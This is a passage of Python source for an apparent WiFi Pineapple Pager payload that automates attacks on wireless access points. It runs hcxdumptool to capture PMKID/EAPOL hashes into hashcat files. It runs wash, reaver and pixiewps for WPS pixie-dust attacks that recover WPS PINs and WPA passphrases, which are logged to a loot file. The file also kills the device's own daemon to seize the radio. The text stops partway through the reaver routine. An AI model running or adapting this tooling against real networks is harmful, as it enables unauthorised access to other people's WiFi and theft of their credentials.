"""External offensive tools for Cinder Pet (PMKID and WPS pixie dust).

Runs optional OpenWrt tools that are not part of the stock Pager image:

* ``hcxdumptool`` + ``hcxtools`` (``hcxpcapngtool``) for clientless PMKID /
  EAPOL capture into hashcat ``.22000`` files
* ``reaver`` (``wash`` + ``reaver``) + ``pixiewps`` for WPS scans and
  pixie-dust PIN/PSK recovery

The engine asks the UI layer to pause Auto Hunt first; it kills any leftover
``pineapd`` before taking over ``wlan1mon``.  Tool installation uses the
bundled ``install_pkg.py`` (``opkg download`` + tarfile) because Pager 2.x
removed ``opkg install``.  Packages are installed once on user confirmation.

Only Python standard library modules available in ``python3-light`` are used.
"""

from __future__ import annotations

import json
import os
import re
import signal
import subprocess
import sys
import threading
import time

DEFAULT_HANDSHAKE_DIR = "/root/loot/handshakes"
DEFAULT_IFACE = "wlan1mon"
DEFAULT_PAYLOAD_DIR = os.path.dirname(os.path.abspath(__file__))

PMKID_PACKAGES = ("hcxdumptool", "hcxtools")
WPS_PACKAGES = ("reaver", "pixiewps")
ALL_PACKAGES = PMKID_PACKAGES + WPS_PACKAGES

# package name -> binaries that package provides (used to detect/verify it)
PACKAGE_BINARIES = (
    ("hcxdumptool", ("hcxdumptool",)),
    ("hcxtools", ("hcxpcapngtool",)),
    ("reaver", ("wash", "reaver")),
    ("pixiewps", ("pixiewps",)),
)
TOOL_BINARIES = {
    "pmkid": ("hcxdumptool", "hcxpcapngtool"),
    "wps": ("wash", "reaver", "pixiewps"),
}
TOOL_PACKAGES = {
    "pmkid": PMKID_PACKAGES,
    "wps": WPS_PACKAGES,
}
SEARCH_DIRS = ("/mmc/usr/sbin", "/mmc/usr/bin", "/mmc/sbin", "/mmc/bin",
               "/usr/sbin", "/usr/bin", "/sbin", "/bin")

WASH_RE = re.compile(
    r"^\s*([0-9a-fA-F]{2}(?::[0-9a-fA-F]{2}){5})\s+(\d+)\s+(-?\d+)\s+"
    r"([\d.]+)\s+(Yes|No)\s+(\S+)\s*(.*)$")
WPS_PIN_RE = re.compile(
    r"WPS\s+pin\s*[:\s]+['\"]?(\d{4,8})", re.I)
WPS_PSK_RE = re.compile(
    r"WPA\s+PSK\s*:\s*['\"]?([^'\"\r\n]+?)['\"]?\s*$", re.I)
WPS_SSID_RE = re.compile(
    r"AP\s+SSID\s*:\s*['\"]?([^'\"\r\n]+?)['\"]?\s*$", re.I)


def normalize_mac(value) -> str:
    """Return AA:BB:CC:DD:EE:FF for a MAC in common formats, else ''."""
    if value is None:
        return ""
    raw = re.sub(r"[^0-9a-fA-F]", "", str(value))
    if len(raw) != 12:
        return ""
    raw = raw.upper()
    return ":".join(raw[i:i + 2] for i in range(0, 12, 2))


def parse_wash_output(text) -> list[dict]:
    """Parse the table printed by ``wash`` (BSSID Ch dBm WPS Lck Vendor ESSID)."""
    rows: list[dict] = []
    for line in str(text or "").splitlines():
        match = WASH_RE.match(line)
        if not match:
            continue
        try:
            channel = int(match.group(2))
            rssi = int(match.group(3))
        except (TypeError, ValueError):
            continue
        rows.append({
            "bssid": match.group(1).upper(),
            "channel": channel,
            "rssi": rssi,
            "wps": match.group(4),
            "locked": match.group(5).strip().lower() == "yes",
            "vendor": match.group(6),
            "ssid": match.group(7).strip(),
        })
    return rows


def parse_wps_output(text) -> dict:
    """Pull PIN / PSK / SSID lines out of reaver output."""
    info = {"pin": "", "psk": "", "ssid": ""}
    for line in str(text or "").splitlines():
        match = WPS_PIN_RE.search(line)
        if match:
            info["pin"] = match.group(1)
        match = WPS_PSK_RE.search(line)
        if match:
            info["psk"] = match.group(1).strip()
        match = WPS_SSID_RE.search(line)
        if match:
            info["ssid"] = match.group(1).strip()
    return info


def count_22000(path) -> tuple[int, int]:
    """Return (pmkid_hashes, eapol_hashes) in a hashcat .22000 file."""
    pmkid = 0
    eapol = 0
    try:
        with open(path, "r", encoding="utf-8", errors="replace") as handle:
            for line in handle:
                line = line.strip()
                if line.startswith("WPA*01*"):
                    pmkid += 1
                elif line.startswith("WPA*02*"):
                    eapol += 1
    except OSError:
        pass
    return pmkid, eapol


class ToolEngine:
    """Background runner for PMKID capture, WPS pixie dust and one-time installs."""

    def __init__(self, state_dir, handshake_dir=None, loot_dir=None,
                 iface=None, payload_dir=None, python_bin=None,
                 run=None, popen=None, which=None, iface_exists=None,
                 clock=None, delay=None, wall_clock=None,
                 poll_interval=0.2, pmkid_seconds=45.0,
                 wps_scan_seconds=10.0, wps_attack_seconds=120.0,
                 install_timeout=300.0):
        self.state_dir = os.fspath(state_dir) if state_dir else "/tmp/cinder-pet"
        self.loot_dir = (os.fspath(loot_dir) if loot_dir else self.state_dir)
        self.handshake_dir = (
            handshake_dir or os.environ.get("CINDER_PET_HANDSHAKES") or
            DEFAULT_HANDSHAKE_DIR)
        self.iface = (iface or os.environ.get("CINDER_PET_HUNT_IFACE") or
                      DEFAULT_IFACE)
        self.payload_dir = (os.fspath(payload_dir) if payload_dir
                            else DEFAULT_PAYLOAD_DIR)
        self.python_bin = python_bin or sys.executable or "python3"
        self.marker_path = os.path.join(self.state_dir, "tools.json")
        self.wps_loot_path = os.path.join(self.loot_dir, "wps_cracked.txt")
        self.poll_interval = float(poll_interval)
        self.pmkid_seconds = float(pmkid_seconds)
        self.wps_scan_seconds = float(wps_scan_seconds)
        self.wps_attack_seconds = float(wps_attack_seconds)
        self.install_timeout = float(install_timeout)
        self._run_fn = run or self._default_run
        self._popen_fn = popen or self._default_popen
        self._which_fn = which
        self._iface_exists = iface_exists or self._default_iface_exists
        self._clock = clock or time.monotonic
        self._wall_clock = wall_clock or time.time
        self._delay = delay or time.sleep
        self._lock = threading.RLock()
        self._stop = threading.Event()
        self._thread = None
        self._proc = None
        self._running = False
        self._stopping = False
        self._kind = ""
        self._phase = ""
        self._state = "idle"
        self._target = ""
        self._target_ap: dict = {}
        self._packages: list[str] = []
        self._started = 0.0
        self._phase_started = 0.0
        self._phase_duration = 0.0
        self._error = ""
        self._result: dict | None = None
        self._pin = ""
        self._psk = ""
        self._log_path = ""
        self._log_offset = 0
        self._log_lines: list[str] = []
        self._last_line = ""
        self._events: list[dict] = []
        self._last_spawn_error = ""

    # -- adapters --------------------------------------------------------
    @staticmethod
    def _default_run(argv, timeout=10):
        try:
            proc = subprocess.run(
                argv, stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                text=True, errors="replace", timeout=timeout, check=False)
            return proc.returncode, proc.stdout or "", proc.stderr or ""
        except FileNotFoundError:
            return 127, "", "%s: not found" % argv[0]
        except subprocess.TimeoutExpired:
            return 124, "", "%s: timed out" % argv[0]
        except OSError as exc:
            return 126, "", str(exc)

    @staticmethod
    def _default_iface_exists(name):
        return os.path.isdir(os.path.join("/sys/class/net", str(name)))

    def _env(self) -> dict:
        env = dict(os.environ)
        parts = ["/mmc/usr/sbin", "/mmc/usr/bin", "/mmc/sbin", "/mmc/bin",
                 "/usr/sbin", "/usr/bin", "/sbin", "/bin"]
        existing = env.get("PATH", "")
        env["PATH"] = ":".join(parts + ([existing] if existing else []))
        ld_path = env.get("LD_LIBRARY_PATH", "")
        prefixes = [d for d in ("/mmc/lib", "/mmc/usr/lib")
                    if d not in ld_path.split(":")]
        if prefixes:
            env["LD_LIBRARY_PATH"] = (":".join(prefixes) +
                                      (":" + ld_path if ld_path else ""))
        return env

    def _default_popen(self, argv, log_path):
        handle = open(log_path, "wb")
        try:
            return subprocess.Popen(
                list(argv), stdout=handle, stderr=subprocess.STDOUT,
                stdin=subprocess.DEVNULL, env=self._env(), close_fds=True)
        finally:
            handle.close()

    def _run(self, argv, timeout=10):
        try:
            result = self._run_fn(list(argv), timeout=timeout)
            if isinstance(result, tuple):
                rc, out, err = (list(result) + ["", ""])[:3]
                return int(rc), str(out or ""), str(err or "")
        except Exception as exc:
            return 126, "", str(exc)
        return 1, "", "invalid command runner result"

    # -- tool detection / one-time marker --------------------------------
    def _search_dirs(self) -> list[str]:
        dirs: list[str] = []
        env_path = os.environ.get("PATH", "")
        for entry in env_path.split(os.pathsep):
            if entry and entry not in dirs:
                dirs.append(entry)
        for entry in SEARCH_DIRS:
            if entry not in dirs:
                dirs.append(entry)
        return dirs

    def find_binary(self, name: str) -> str:
        name = str(name or "")
        if not name:
            return ""
        if self._which_fn is not None:
            try:
                found = self._which_fn(name)
            except Exception:
                found = ""
            return str(found or "")
        if os.path.isabs(name):
            return name if (os.path.isfile(name) and
                            os.access(name, os.X_OK)) else ""
        for directory in self._search_dirs():
            path = os.path.join(directory, name)
            if os.path.isfile(path) and os.access(path, os.X_OK):
                return path
        return ""

    def ready(self, kind: str) -> bool:
        binaries = TOOL_BINARIES.get(str(kind or ""), ())
        return bool(binaries) and all(self.find_binary(b) for b in binaries)

    def missing_binaries(self, kind: str) -> list[str]:
        return [b for b in TOOL_BINARIES.get(str(kind or ""), ())
                if not self.find_binary(b)]

    def _binaries_for_packages(self, packages) -> list[str]:
        wanted = set(str(p) for p in (packages or ()))
        out: list[str] = []
        for pkg, binaries in PACKAGE_BINARIES:
            if pkg in wanted:
                for binary in binaries:
                    if binary not in out:
                        out.append(binary)
        return out

    def all_binaries(self) -> list[str]:
        out: list[str] = []
        for _pkg, binaries in PACKAGE_BINARIES:
            for binary in binaries:
                if binary not in out:
                    out.append(binary)
        return out

    def missing_packages(self) -> list[str]:
        """Packages needed by every missing PMKID/WPS binary, in stable order."""
        packages: list[str] = []
        for pkg, binaries in PACKAGE_BINARIES:
            if any(not self.find_binary(binary) for binary in binaries):
                packages.append(pkg)
        return packages

    def load_marker(self) -> dict:
        try:
            with open(self.marker_path, "r", encoding="utf-8") as handle:
                data = json.load(handle)
            return data if isinstance(data, dict) else {}
        except (OSError, ValueError):
            return {}

    def _write_marker(self, packages, installed) -> None:
        try:
            os.makedirs(self.loot_dir, exist_ok=True)
            data = {
                "installed_at": self._wall_clock(),
                "packages": list(packages),
                "binaries": {name: self.find_binary(name)
                             for name in self.all_binaries()},
                "installed": list(installed or []),
            }
            tmp = self.marker_path + ".tmp"
            with open(tmp, "w", encoding="utf-8") as handle:
                json.dump(data, handle, indent=2, sort_keys=True)
            try:
                os.chmod(tmp, 0o600)
            except OSError:
                pass
            os.replace(tmp, self.marker_path)
        except OSError:
            pass

    # -- events / state --------------------------------------------------
    def _emit(self, event_type: str, **data) -> None:
        event = {"type": event_type, "at": self._wall_clock()}
        event.update(data)
        with self._lock:
            self._events.append(event)
            if len(self._events) > 50:
                self._events = self._events[-50:]

    def drain_events(self) -> list[dict]:
        with self._lock:
            events = list(self._events)
            self._events = []
            return events

    def status(self) -> dict:
        with self._lock:
            now = self._clock()
            phase_elapsed = (max(0.0, now - self._phase_started)
                             if self._phase_started else 0.0)
            if not self._running and self._result is not None:
                phase_elapsed = float(self._result.get("elapsed") or 0.0)
            total_elapsed = (max(0.0, now - self._started)
                             if self._started else 0.0)
            duration = float(self._phase_duration or 0.0)
            progress = 0.0
            if duration > 0:
                progress = min(100.0, 100.0 * phase_elapsed / duration)
            return {
                "running": self._running,
                "stopping": self._stopping,
                "kind": self._kind,
                "phase": self._phase,
                "state": self._state,
                "target": self._target,
                "target_ap": dict(self._target_ap),
                "packages": list(self._packages),
                "elapsed": int(max(0.0, phase_elapsed)),
                "phase_elapsed": phase_elapsed,
                "duration": int(duration),
                "phase_duration": duration,
                "total_elapsed": int(total_elapsed),
                "progress": progress,
                "log_tail": list(self._log_lines[-5:]),
                "last_line": self._last_line,
                "pin": self._pin,
                "psk": self._psk,
                "error": self._error,
                "result": dict(self._result) if self._result else None,
            }

    def is_running(self) -> bool:
        with self._lock:
            return self._running

    # -- background plumbing ---------------------------------------------
    def _new_log(self, name: str) -> str:
        path = "/tmp/cinder-pet-%s-%d.log" % (name, os.getpid())
        try:
            os.unlink(path)
        except OSError:
            pass
        return path

    def _append_log_text(self, text: str) -> None:
        lines = [line.strip() for line in str(text or "").splitlines()
                 if line.strip()]
        if not lines:
            return
        with self._lock:
            self._log_lines.extend(lines)
            if len(self._log_lines) > 60:
                self._log_lines = self._log_lines[-60:]
            self._last_line = lines[-1][:140]

    def _poll_log(self, log_path=None) -> str:
        path = log_path or self._log_path
        if not path:
            return ""
        try:
            size = os.path.getsize(path)
        except OSError:
            return ""
        with self._lock:
            offset = self._log_offset
        if size < offset:
            offset = 0
        if size == offset:
            return ""
        try:
            with open(path, "rb") as handle:
                handle.seek(offset)
                chunk = handle.read()
        except OSError:
            return ""
        with self._lock:
            self._log_offset = offset + len(chunk)
        text = chunk.decode("utf-8", "replace")
        self._append_log_text(text)
        return text

    @staticmethod
    def _read_log(log_path) -> str:
        try:
            with open(log_path, "r", encoding="utf-8", errors="replace") as fh:
                return fh.read()
        except OSError:
            return ""

    def _tail_lines(self, count=4) -> list[str]:
        with self._lock:
            rows = [line for line in self._log_lines if line.strip()]
            return rows[-int(count):] if count > 0 else []

    def _set_progress(self, phase=None, state=None, duration=None) -> None:
        now = self._clock()
        with self._lock:
            if phase is not None:
                self._phase = phase
            if state is not None:
                self._state = state
            if duration is not None:
                self._phase_started = now
                self._phase_duration = float(duration)

    def _spawn(self, argv, log_path):
        with self._lock:
            self._log_path = log_path
            self._log_offset = 0
            self._log_lines = []
            self._last_line = ""
            self._last_spawn_error = ""
        try:
            proc = self._popen_fn(list(argv), log_path)
        except Exception as exc:
            with self._lock:
                self._last_spawn_error = str(exc)
            return None
        if proc is None:
            with self._lock:
                self._last_spawn_error = self._last_spawn_error or "spawn failed"
            return None
        with self._lock:
            self._proc = proc
        return proc

    @staticmethod
    def _proc_poll(proc):
        try:
            return proc.poll()
        except Exception:
            return -1

    def _wait_proc(self, proc, log_path, deadline, on_output=None):
        """Wait for a child, caller stop or deadline.

        Returns ``(returncode, timed_out, stopped)``.
        """
        while True:
            text = self._poll_log(log_path)
            if text and on_output is not None:
                try:
                    on_output(text)
                except Exception:
                    pass
            rc = self._proc_poll(proc)
            if self._stop.is_set():
                return rc, False, True
            if rc is not None:
                return rc, False, False
            if self._clock() >= deadline:
                return None, True, False
            self._delay(self.poll_interval)

    def _stop_proc(self, proc) -> None:
        if proc is None:
            return
        if self._proc_poll(proc) is not None:
            return
        try:
            if hasattr(proc, "send_signal"):
                proc.send_signal(signal.SIGINT)
            else:
                proc.terminate()
        except Exception:
            try:
                proc.terminate()
            except Exception:
                pass
        try:
            proc.wait(timeout=2)
            return
        except Exception:
            pass
        try:
            proc.terminate()
        except Exception:
            pass
        try:
            proc.wait(timeout=2)
            return
        except Exception:
            pass
        try:
            proc.kill()
        except Exception:
            pass
        try:
            proc.wait(timeout=1)
        except Exception:
            pass

    def _launch(self, kind: str, target: str, worker, phase: str, state: str,
                duration: float, target_ap=None, packages=None) -> bool:
        with self._lock:
            if self._running:
                return False
            self._running = True
            self._stopping = False
            self._stop = threading.Event()
            self._kind = kind
            self._phase = phase
            self._state = state
            self._target = target
            self._target_ap = dict(target_ap or {})
            self._packages = list(packages or [])
            self._started = self._clock()
            self._phase_started = self._started
            self._phase_duration = float(duration or 0.0)
            self._error = ""
            self._result = None
            self._pin = ""
            self._psk = ""
            self._log_lines = []
            self._last_line = ""
            self._log_path = ""
            self._log_offset = 0
            self._thread = threading.Thread(
                target=self._worker_wrap, args=(worker,),
                name="cinder-tool-%s" % kind, daemon=True)
        self._thread.start()
        return True

    def _worker_wrap(self, worker) -> None:
        result: dict = {"ok": False, "kind": "", "error": "", "message": ""}
        try:
            produced = worker()
            if isinstance(produced, dict):
                result = produced
            else:
                result["ok"] = bool(produced)
        except Exception as exc:
            result.update(ok=False, error=str(exc),
                          message=str(exc))
        proc = None
        with self._lock:
            proc = self._proc
            self._proc = None
        if proc is not None and self._proc_poll(proc) is None:
            self._stop_proc(proc)
        with self._lock:
            result.setdefault("kind", self._kind)
            if not result.get("kind"):
                result["kind"] = self._kind
            final_kind = result.get("kind") or self._kind
            if "elapsed" not in result:
                result["elapsed"] = int(max(0.0, self._clock() - self._started))
            if "log_tail" not in result:
                result["log_tail"] = self._tail_lines(5)
            self._result = dict(result)
            self._running = False
            self._stopping = False
            self._proc = None
            if result.get("ok"):
                self._state = "done"
            else:
                self._state = "error"
                self._error = str(result.get("error") or self._error or "")
            event_type = ("install_done" if final_kind == "install"
                          else "tool_done")
            event = {"type": event_type}
            event.update(result)
            self._events.append(event)
            if len(self._events) > 50:
                self._events = self._events[-50:]

    def stop(self, wait: bool = False) -> None:
        with self._lock:
            self._stop.set()
            thread = self._thread
            proc = self._proc
            if self._running:
                self._stopping = True
                if self._state not in ("converting", "installing"):
                    self._state = "stopping"
        if proc is not None and self._proc_poll(proc) is None:
            try:
                if hasattr(proc, "send_signal"):
                    proc.send_signal(signal.SIGINT)
                else:
                    proc.terminate()
            except Exception:
                pass
        if (wait and thread is not None and
                thread is not threading.current_thread()):
            try:
                thread.join(timeout=8.0)
            except Exception:
                pass

    # -- radio prep ------------------------------------------------------
    def _prepare_radio(self) -> None:
        if not self._iface_exists(self.iface):
            raise RuntimeError("%s not found" % self.iface)
        self._run(["killall", "pineapd"], timeout=5)
        self._delay(0.3)

    # -- install ---------------------------------------------------------
    def start_install(self, packages=None) -> bool:
        packages = list(packages if packages is not None
                        else self.missing_packages())
        if not packages:
            return False
        label = ", ".join(packages)
        return self._launch(
            "install", label,
            lambda: self._install_worker(packages),
            phase="install", state="installing",
            duration=0.0, packages=packages)

    def _install_worker(self, packages) -> dict:
        result = {
            "kind": "install", "ok": False, "packages": list(packages),
            "installed": [], "error": "", "message": "", "log_tail": [],
            "elapsed": 0,
        }
        start = self._clock()
        try:
            installer = os.path.join(self.payload_dir, "install_pkg.py")
            if not os.path.isfile(installer):
                raise RuntimeError("install_pkg.py missing from payload")
            attempts = [
                [self.python_bin, installer] + list(packages),
                [self.python_bin, installer, "--dest", "/mmc"] + list(packages),
            ]
            last_tail: list[str] = []
            for idx, argv in enumerate(attempts):
                if self._stop.is_set():
                    result["error"] = "Cancelled"
                    break
                log_path = self._new_log("install-%d" % idx)
                proc = self._spawn(argv, log_path)
                if proc is None:
                    result["error"] = ("could not start installer: " +
                                       self._last_spawn_error)
                    continue
                rc, timed_out, stopped = self._wait_proc(
                    proc, log_path, self._clock() + self.install_timeout)
                if rc is None:
                    self._stop_proc(proc)
                    self._poll_log(log_path)
                with self._lock:
                    self._proc = None
                last_tail = self._tail_lines(8)
                if self._stop.is_set():
                    result["error"] = "Cancelled"
                    break
                required = self._binaries_for_packages(packages)
                still = [b for b in required if not self.find_binary(b)]
                if not still:
                    result["ok"] = True
                    result["installed"] = [b for b in required
                                           if self.find_binary(b)]
                    break
                result["error"] = ("Installer did not provide: " +
                                   ", ".join(still))
            if result["ok"]:
                self._write_marker(packages, result["installed"])
                result["message"] = "Tools installed: " + ", ".join(packages)
            else:
                if not result["error"]:
                    result["error"] = "Tool install failed"
                result["message"] = "Tool install failed"
            result["log_tail"] = last_tail or self._tail_lines(8)
        except Exception as exc:
            result["error"] = str(exc)
            result["message"] = str(exc)
            result["log_tail"] = self._tail_lines(8)
        result["elapsed"] = int(max(0.0, self._clock() - start))
        return result

    # -- PMKID -----------------------------------------------------------
    def start_pmkid(self, ap, seconds=None) -> bool:
        target = dict(ap or {})
        mac = normalize_mac(target.get("mac") or target.get("bssid"))
        ssid = str(target.get("ssid") or target.get("hostname") or "")
        channel = self._to_int(target.get("channel"), 0)
        label = "%s %s ch%s" % (ssid or "[hidden]", mac or "-",
                                channel or "-")
        duration = self.pmkid_seconds if seconds is None else float(seconds)
        return self._launch(
            "pmkid", label,
            lambda: self._pmkid_worker(target, duration),
            phase="capture", state="running",
            duration=duration, target_ap=target)

    @staticmethod
    def _to_int(value, default=0) -> int:
        try:
            return int(value)
        except (TypeError, ValueError):
            return default

    def _compile_bpf(self, mac: str) -> str:
        hcx = self.find_binary("hcxdumptool")
        if not hcx or not mac:
            return ""
        mac_hex = mac.replace(":", "").lower()
        rc, out, err = self._run(
            [hcx, "--bpfc=wlan addr3 %s" % mac_hex], timeout=8)
        text = (out or "").strip()
        if rc != 0 or not text:
            return ""
        path = "/tmp/cinder-pet-pmkid-%d.bpf" % os.getpid()
        try:
            with open(path, "w", encoding="utf-8") as handle:
                handle.write(text + "\n")
            return path
        except OSError:
            return ""

    @staticmethod
    def _channel_flag(channel: int):
        if channel <= 0:
            return []
        if channel <= 14:
            band = "a"
        elif channel <= 177:
            band = "b"
        else:
            band = "c"
        return ["-c", "%d%s" % (channel, band)]

    def _pmkid_command(self, ap: dict, capfile: str, bpffile: str = ""):
        hcx = self.find_binary("hcxdumptool")
        if not hcx:
            raise RuntimeError("hcxdumptool not installed")
        mac = normalize_mac(ap.get("mac") or ap.get("bssid"))
        if not mac:
            raise RuntimeError("no target BSSID")
        argv = [hcx, "-i", self.iface, "-w", capfile, "--rds=1"]
        if bpffile:
            argv.append("--bpf=" + bpffile)
        channel = self._to_int(ap.get("channel"), 0)
        if channel > 0:
            argv += self._channel_flag(channel)
        else:
            argv.append("-F")
        return argv

    def _pmkid_worker(self, ap: dict, duration: float) -> dict:
        result = {
            "kind": "pmkid", "ok": False, "stopped": False,
            "ap": normalize_mac(ap.get("mac") or ap.get("bssid")),
            "ssid": str(ap.get("ssid") or ap.get("hostname") or ""),
            "channel": self._to_int(ap.get("channel"), 0),
            "hash_file": "", "pcap_file": "", "pmkid_count": 0,
            "eapol_count": 0, "total": 0, "error": "", "message": "",
            "log_tail": [], "elapsed": 0,
        }
        start = self._clock()
        bpffile = ""
        try:
            os.makedirs(self.handshake_dir, exist_ok=True)
            os.makedirs(self.loot_dir, exist_ok=True)
            hcx = self.find_binary("hcxdumptool")
            conv = self.find_binary("hcxpcapngtool")
            missing = [name for name, path in
                       (("hcxdumptool", hcx), ("hcxpcapngtool", conv))
                       if not path]
            if missing:
                raise RuntimeError("missing tools: " + ", ".join(missing))
            mac = normalize_mac(ap.get("mac") or ap.get("bssid"))
            if not mac:
                raise RuntimeError("no target BSSID")
            self._prepare_radio()
            ts = time.strftime("%Y%m%d_%H%M%S",
                               time.localtime(self._wall_clock()))
            base = "pmkid_%s_%s" % (mac.replace(":", "").lower(), ts)
            suffix = 1
            while (os.path.exists(os.path.join(self.handshake_dir,
                                               base + ".pcapng")) or
                   os.path.exists(os.path.join(self.handshake_dir,
                                               base + ".22000"))):
                base = "pmkid_%s_%s_%d" % (
                    mac.replace(":", "").lower(), ts, suffix)
                suffix += 1
            capfile = os.path.join(self.handshake_dir, base + ".pcapng")
            hashfile = os.path.join(self.handshake_dir, base + ".22000")
            essidfile = os.path.join(self.loot_dir, base + "_essids.txt")
            result["pcap_file"] = capfile
            bpffile = self._compile_bpf(mac)
            argv = self._pmkid_command(ap, capfile, bpffile)
            self._set_progress(phase="capture", state="running",
                               duration=duration)
            log_path = self._new_log("pmkid")
            proc = self._spawn(argv, log_path)
            if proc is None:
                raise RuntimeError("could not start hcxdumptool: " +
                                   (self._last_spawn_error or "spawn failed"))
            rc, timed_out, stopped = self._wait_proc(
                proc, log_path, start + duration)
            if rc is None:
                self._stop_proc(proc)
                self._poll_log(log_path)
            with self._lock:
                self._proc = None
            result["stopped"] = bool(stopped)
            captured = False
            if os.path.isfile(capfile) and os.path.getsize(capfile) > 0:
                self._set_progress(phase="converting", state="converting",
                                   duration=0.0)
                self._run([conv, "-o", hashfile, "-E", essidfile, capfile],
                          timeout=30)
                pmkid, eapol = count_22000(hashfile)
                if pmkid or eapol:
                    captured = True
                    result.update(
                        ok=True, hash_file=hashfile, pcap_file=capfile,
                        pmkid_count=pmkid, eapol_count=eapol,
                        total=pmkid + eapol)
                    try:
                        os.chmod(hashfile, 0o600)
                    except OSError:
                        pass
                else:
                    for path in (hashfile, essidfile):
                        try:
                            os.unlink(path)
                        except OSError:
                            pass
                    result["pcap_file"] = capfile
                    if stopped:
                        result["error"] = "Stopped - no hashes captured"
                    else:
                        result["error"] = "No PMKID or EAPOL captured"
            else:
                if stopped:
                    result["error"] = "Stopped - no capture file"
                else:
                    result["error"] = ("No capture file (interface error, "
                                       "see output)")
            if captured:
                result["message"] = (
                    "PMKID strike: %d hashes caught" % result["total"])
            elif not result["message"]:
                result["message"] = result["error"]
        except Exception as exc:
            result["ok"] = False
            result["error"] = str(exc)
            result["message"] = str(exc)
        finally:
            if bpffile:
                try:
                    os.unlink(bpffile)
                except OSError:
                    pass
            result["log_tail"] = self._tail_lines(6)
            result["elapsed"] = int(max(0.0, self._clock() - start))
        return result

    # -- WPS pixie dust --------------------------------------------------
    def start_wps(self, ap, scan_seconds=None, attack_seconds=None) -> bool:
        target = dict(ap or {})
        mac = normalize_mac(target.get("mac") or target.get("bssid"))
        ssid = str(target.get("ssid") or target.get("hostname") or "")
        channel = self._to_int(target.get("channel"), 0)
        label = "%s %s ch%s" % (ssid or "[hidden]", mac or "-",
                                channel or "-")
        scan = self.wps_scan_seconds if scan_seconds is None else float(scan_seconds)
        attack = (self.wps_attack_seconds if attack_seconds is None
                  else float(attack_seconds))
        return self._launch(
            "wps", label,
            lambda: self._wps_worker(target, scan, attack),
            phase="scan", state="running",
            duration=scan, target_ap=target)

    def _save_wps_loot(self, bssid: str, ssid: str, channel: int,
                       pin: str, psk: str) -> str:
        try:
            os.makedirs(self.loot_dir, exist_ok=True)
            stamp = time.strftime("%Y-%m-%d %H:%M:%S",
                                  time.localtime(self._wall_clock()))
            line = ("%s  BSSID=%s  SSID=%s  CH=%s  PIN=%s  PSK=%s\n" %
                    (stamp, bssid or "-", ssid or "-", channel or "-",
                     pin or "-", psk or "-"))
            flags = os.O_WRONLY | os.O_CREAT | os.O_APPEND
            fd = os.open(self.wps_loot_path, flags, 0o600)
            with os.fdopen(fd, "a", encoding="utf-8") as handle:
                handle.write(line)
            try:
                os.chmod(self.wps_loot_path, 0o600)
            except OSError:
                pass
            return self.wps_loot_path
        except OSError:
            return ""

    def _wash_command(self, channel: int):
        wash = self.find_binary("wash")
        if not wash:
            raise RuntimeError("wash not installed")
        argv = [wash, "-i", self.iface]
        if channel > 0:
            if channel > 14:
                argv.append("-5")
            argv += ["-c", str(channel)]
        return argv

    def _reaver_command(self, bssid: str, channel: int, extra):
        reaver = self.find_binary("reaver")
        if not reaver:
            raise RuntimeError("reaver not installed")
        argv = [reaver, "-i", self.iface, "-b", bssid, "-c", str(channel),
                "-vv"]
        if channel > 14:
            argv.append("-5")
        argv += list(extra)
        return argv

    def _wps_worker(self, ap: dict, scan_seconds: float,
                    attack_seconds: float) -> dict:
        result = {
            "kind": "wps", "ok": False, "stopped": False, "locked": False,
            "ap": normalize_mac(ap.get("mac") or ap.get("bssid")),
            "ssid": str(ap.get("ssid") or ap.get("hostname") or ""),
            "channel": self._to_int(ap.get("channel"), 0),
            "pin": "", "psk": "", "loot_file": "", "wps_version": "",
            "vendor": "", "wps_rssi": 0, "error": "", "message": "",
            "log_tail": [], "elapsed": 0,
        }
        start = self._clock()
        total = scan_seconds + attack_seconds
        deadline = start + total
        try:
            os.makedirs(self.loot_dir, exist_ok=True)
            target = normalize_mac(ap.get("mac") or ap.get("bssid"))
            channel = self._to_int(ap.get("channel"), 0)
            ssid = result["ssid"]
            if not target:
                raise RuntimeError("no target BSSID")
            if channel > 177:
                raise RuntimeError("WPS tools support 2.4/5 GHz targets only")
            missing = self.missing_binaries("wps")
            if missing:
                raise RuntimeError("missing tools: " + ", ".join(missing))
            self._prepare_radio()

            # Phase 1: wash scan on the target channel.
            self._set_progress(phase="scan", state="running",
                               duration=scan_seconds)
            wash_argv = self._wash_command(channel)
            wash_log = self._new_log("wps-wash")
            proc = self._spawn(wash_argv, wash_log)
            if proc is None:
                raise RuntimeError("could not start wash: " +
                                   (self._last_spawn_error or "spawn failed"))
            found = None
            scan_deadline = min(deadline, self._clock() + scan_seconds)
            while True:
                self._poll_log(wash_log)
                rows = parse_wash_output(self._read_log(wash_log))
                for row in rows:
                    if row["bssid"].upper() == target.upper():
                        found = row
                        break
                if found:
                    break
                rc = self._proc_poll(proc)
                if rc is not None:
                    break
                if self._stop.is_set():
                    break
                if self._clock() >= scan_deadline:
                    break
                self._delay(self.poll_interval)
            if self._proc_poll(proc) is None:
                self._stop_proc(proc)
            self._poll_log(wash_log)
            with self._lock:
                self._proc = None
            rows = parse_wash_output(self._read_log(wash_log))
            for row in rows:
                if row["bssid"].upper() == target.upper():
                    found = row
                    break
            if self._stop.is_set():
                result["stopped"] = True
                raise RuntimeError("Stopped during WPS scan")
            if not found:
                raise RuntimeError(
                    "No WPS response from target (WPS may be disabled, "
                    "out of range or patched)")
            result["wps_version"] = str(found.get("wps") or "")
            result["vendor"] = str(found.get("vendor") or "")
            result["wps_rssi"] = int(found.get("rssi") or 0)
            if found.get("locked"):
                result["locked"] = True
                raise RuntimeError("WPS is locked on target")

            # Phase 2: reaver pixie dust, then finish with the PIN if needed.
            pin = ""
            psk = ""

            def run_reaver(extra, seconds, phase, state):
                nonlocal pin, psk
                self._set_progress(phase=phase, state=state, duration=seconds)
                argv = self._reaver_command(target, channel, extra)
                log_path = self._new_log("wps-" + phase)
                proc = self._spawn(argv, log_path)
                if proc is None:
                    raise RuntimeError("could not start reaver: " +
                                       (self._last_spawn_error or
                                        "spawn failed"))
                end_at = min(deadline, self._clock() + seconds)
                while True:
                    self._poll_log(log_path)
                    parsed = parse_wps_output(self._read_log(log_path))
                    if parsed["pin"]:
                        pin = parsed["pin"]
                        with self._lock:
                            self._pin = pin
                    if parsed["psk"]:
                        psk = parsed["psk"]
                        with self._lock:
                            self._psk = psk
                    if psk:
                        break
                    rc = self._proc_poll(proc)
                    if rc is not None:
                        break
                    if self._stop.is_set():
                        break
                    if self._clock() >= end_at:
                        break
                    self._delay(self.poll_interval)
                if self._proc_poll(proc) is None:
                    self._stop_proc(proc)
                self._poll_log(log_path)
                with self._lock:
                    self._proc = None
